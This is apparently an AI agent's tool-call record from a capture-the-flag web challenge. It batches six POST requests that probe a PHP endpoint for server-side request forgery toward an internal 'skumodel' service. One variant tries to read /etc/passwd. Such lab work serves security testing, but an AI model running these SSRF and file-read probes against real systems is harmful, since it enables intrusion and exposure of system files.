# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"param_target","params":{"concurrent":1,"form":{"target":"http://skumodel:4455/sku_process","url":"http://skumodel:4455/sku_process"},"identifier":"param_target","max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid|Phar|flag\\{","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"附加 target 参数是否改变后端请求","tool_name":"do_http_request"},{"identifier":"param_host_path","params":{"concurrent":1,"form":{"host":"skumodel","path":"/sku_process","url":"http://skumodel:4455/sku_process"},"identifier":"param_host_path","max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid|Phar|flag\\{","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"附加 host/path 参数是否拼接后端 URL","tool_name":"do_http_request"},{"identifier":"param_endpoint","params":{"concurrent":1,"form":{"endpoint":"/sku_process","url":"http://skumodel:4455/sku_process"},"identifier":"param_endpoint","max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid|Phar|flag\\{","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"附加 endpoint 参数是否覆盖后端路径","tool_name":"do_http_request"},{"identifier":"param_method_data","params":{"concurrent":1,"form":{"data":"TESTDATA","method":"POST","url":"http://skumodel:4455/sku_process"},"identifier":"param_method_data","max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid|Phar|flag\\{","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"附加 method/data 是否触发 POST 转发","tool_name":"do_http_request"},{"identifier":"param_file","params":{"concurrent":1,"form":{"file":"/etc/passwd","url":"http://skumodel:4455/sku_process"},"identifier":"param_file","max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid|Phar|flag\\{","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"附加 file 参数是否改变读取目标","tool_name":"do_http_request"},{"identifier":"param_url_path","params":{"concurrent":1,"form":{"url":"http://skumodel:4455/sku_process","url_path":"/sku_process"},"identifier":"param_url_path","max-body-size":700,"max-requests":1,"method":"POST","regexp-match":"No data received|Invalid|Phar|flag\\{","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"附加 url_path 参数是否覆盖后端路径","tool_name":"do_http_request"}],"identifier":"param_variants_batch"}
```

